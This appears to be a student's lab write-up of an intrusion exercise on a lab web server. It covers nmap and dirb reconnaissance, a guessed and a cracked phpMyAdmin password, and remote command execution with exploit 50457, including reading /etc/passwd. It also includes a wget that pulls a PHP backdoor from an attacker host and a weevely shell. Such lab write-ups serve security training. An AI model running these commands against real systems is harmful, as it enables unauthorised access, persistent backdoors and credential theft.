LAB:

Find target ip:
- sudo nmap 10.0.5.1-254
- nslookup 10.0.5.1-254 10.0.5.22

ip is 10.0.5.28!

Now time to do some recon:
- sudo nmap -sV 10.0.5.28

port 80/tcp open, time to see whats hosted. 

- dirb http://10.0.5.28

found phpmyadmin!

Literally guessed the password because its gandalf and shallnotpass just makes sense, but using cewl to generate a wordlist is the usual strat. 

Now that youre in phpmyadmin you can look around.

Eventually went to the users and hit edit on root and found a string, went online to a cracker tool and got the password "gandalfthewhite" for root

Now that we have root on this webserver, we can upload our script in the "User" table in phpmyadmin and connect!

cp /usr/share/webshells/php/simple-backdoor.php .
mv simple-backdoor.php exploitBackdoor.php
weevely generate pass /home/champuser/week10/exploitBackdoor.php

Then upload!

Script:

searchsploit -m 50457 #downloads script
python ./50457 10.0.5.28 80 /phpmyadmin gandalf shallnotpass ls #runs ls remotely
python ./50457 10.0.5.28 80 /phpmyadmin gandalf shallnotpass id #same here
python ./50457 10.0.5.28 80 /phpmyadmin gandalf shallnotpass 'cat /etc/passwd' #same here

Now use it to create a script on the machine and give it executable priv! OR use the one you already uploaded in the user DB table

- python 50457.py 10.0.5.28 80 /phpmyadmin gandalf shallnotpass "wget http://10.0.99.31:8000/simple-backdoor.php"
- chmod +x backdoor file

- weevely http://10.0.5.28/phpmyadmin/simple-backdoor.php

Shells open!

Find writeable files:

 - find /dir -xdev -perm +o=w ! \( -type d -perm +o=t \) ! -type l -print